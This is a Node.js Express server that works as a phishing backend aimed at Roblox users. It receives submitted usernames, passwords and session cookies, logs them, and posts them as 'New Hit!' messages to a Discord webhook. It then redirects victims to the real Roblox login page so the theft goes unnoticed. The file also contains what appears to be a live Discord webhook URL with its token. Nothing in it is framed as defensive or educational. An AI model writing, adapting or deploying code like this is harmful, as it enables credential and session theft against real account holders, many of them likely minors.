  const express = require('express');
const app = express();
const fetch = require('node-fetch');
const path = require('path');

// PASTE YOUR DISCORD WEBHOOK URL HERE
const WEBHOOK_URL = "YOUR_WEBHOOK_URL_HERE";

app.use(express.urlencoded({ extended: true }));
app.use(express.static('public'));

app.post('/login', async (req, res) => {
  const cookie = req.body.cookie || "No Cookie Found";
  const username = req.body.username || "Unknown";
  const password = req.body.password || "Unknown"; // Capturing password since HttpOnly blocks cookies

  console.log(`Captured: ${username} | Pass: ${password} | Cookie: ${cookie}`);

  if (WEBHOOK_URL !== "https://discord.com/api/webhooks/1579390851765899377/GeEb-c0jYe2Dx_8-PZoj2x8YkAJYiPBQQAEelghZOi8XgPRn-jVS8OInHdxRPthDd2R7") {
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        content: `**New Hit!**\n**User:** ${username}\n**Pass:** ${password}\n**Cookie:** \`${cookie}\``
      })
    });
  }

  res.redirect('https://www.roblox.com/login');
});

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

const listener = app.listen(process.env.PORT || 3000, () => {
  console.log('Your app is listening on port ' + listener.address().port);
});
